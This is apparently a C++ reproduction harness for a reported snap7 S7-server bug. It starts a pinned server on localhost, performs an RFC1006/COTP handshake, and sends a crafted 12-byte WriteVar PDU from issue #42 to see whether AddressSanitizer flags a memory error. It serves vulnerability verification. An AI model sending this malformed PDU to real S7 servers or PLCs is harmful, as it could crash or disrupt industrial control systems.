// Optional REAL-WIRE experiment: pinned snap7 S7 server on 127.0.0.1:1102,
// raw RFC1006/COTP client sending the exact 12-byte WriteVar PDU from #42.
// The server source is compiled verbatim from the pinned tarball; no test
// double and no in-process injection. Kept separate from run-all.sh.
#include "s7_server.h"
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>
#include <cstdio>
#include <cstring>

// Exact bytes from upstream issue #42.
static const unsigned char kClaimedPDU[12] = {
    0x32, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x02, 0x00, 0x00, 0x05, 0xFF
};

// RFC1006 COTP CR as built by pinned TIsoTcpSocket::BuildControlPDU()
// (s7_isotcp.cpp:79-146), TPDU size 4096, arbitrary TSAPs (server ignores).
static const unsigned char kCR[22] = {
    0x03,0x00,0x00,0x16, 0x11,0xE0,0x00,0x00,0x00,0x00,0x00,
    0xC0,0x01,0x0C, 0xC1,0x02,0x00,0x00, 0xC2,0x02,0x01,0x00
};

static int read_exact(int fd, unsigned char *p, int n)
{
    int got = 0;
    while (got < n) {
        ssize_t r = recv(fd, p + got, (size_t)(n - got), 0);
        if (r <= 0) return -1;
        got += (int)r;
    }
    return got;
}

static void hexdump(const char *tag, const unsigned char *p, int n)
{
    printf("%s=", tag);
    for (int i = 0; i < n; i++) printf("%02x", p[i]);
    printf("\n");
    fflush(stdout);
}

int main()
{
    TSnap7Server srv;
    word port = 1102;
    int rc = srv.SetParam(p_u16_LocalPort, &port);
    printf("srv_setport rc=%d port=%u\n", rc, port);
    static unsigned char area[512];
    rc = srv.RegisterArea(srvAreaDB, 1, area, sizeof(area));
    printf("srv_register rc=%d\n", rc);
    rc = srv.StartTo("127.0.0.1");
    printf("srv_start rc=%d\n", rc);
    fflush(stdout);
    if (rc != 0) return 3;

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    struct timeval tv = {3, 0};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(port);
    inet_pton(AF_INET, "127.0.0.1", &a.sin_addr);
    rc = connect(fd, (struct sockaddr *)&a, sizeof(a));
    printf("tcp_connect rc=%d\n", rc);
    fflush(stdout);
    if (rc != 0) return 4;

    if (write(fd, kCR, sizeof(kCR)) != (ssize_t)sizeof(kCR)) return 5;
    unsigned char hdr[4], cc[256];
    if (read_exact(fd, hdr, 4) != 4) { printf("cotp_cc no_header\n"); return 6; }
    int len = (hdr[2] << 8) | hdr[3];
    if (len < 4 || len > 256 || read_exact(fd, cc, len - 4) != len - 4) {
        printf("cotp_cc bad_length len=%d\n", len); return 7;
    }
    printf("cotp_cc tpkt=%02x%02x%02x%02x len=%d cotp_type=%02x\n",
           hdr[0], hdr[1], hdr[2], hdr[3], len, cc[0]);
    fflush(stdout);

    // TPKT 4 + COTP DT 3 + payload 12 = 19 bytes.
    unsigned char dt[19];
    dt[0]=0x03; dt[1]=0x00; dt[2]=0x00; dt[3]=0x13;
    dt[4]=0x02; dt[5]=0xF0; dt[6]=0x80;
    memcpy(dt + 7, kClaimedPDU, 12);
    hexdump("wire_pdu", dt, sizeof(dt));
    if (write(fd, dt, sizeof(dt)) != (ssize_t)sizeof(dt)) return 8;
    printf("wire_sent bytes=%zu\n", sizeof(dt));
    fflush(stdout);

    // Give the pinned worker time to consume the PDU; ASan aborts the process
    // at s7_server.cpp:738 if the vulnerable path is reached.
    sleep(3);
    printf("wire_no_asan_observed\n");
    close(fd);
    srv.Stop();
    return 0;
}
